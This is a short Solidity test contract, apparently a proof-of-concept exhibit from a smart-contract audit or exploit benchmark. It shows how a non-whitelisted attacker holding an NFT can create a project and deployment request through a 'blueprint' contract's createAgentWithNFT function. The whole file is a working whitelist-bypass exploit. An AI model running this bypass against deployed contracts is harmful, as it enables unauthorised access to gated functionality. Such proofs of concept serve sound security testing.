// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 0);

        require(!blueprint.isWhitelistUser(attacker), "attacker is whitelisted");

        bytes32 pid = keccak256("whitelist-bypass-project");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid,
            "proposal",
            address(0),
            "https://server",
            uint256(0)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getLatestUserProjectID(attacker), pid, "project not created for attacker");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request created");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
    }
}
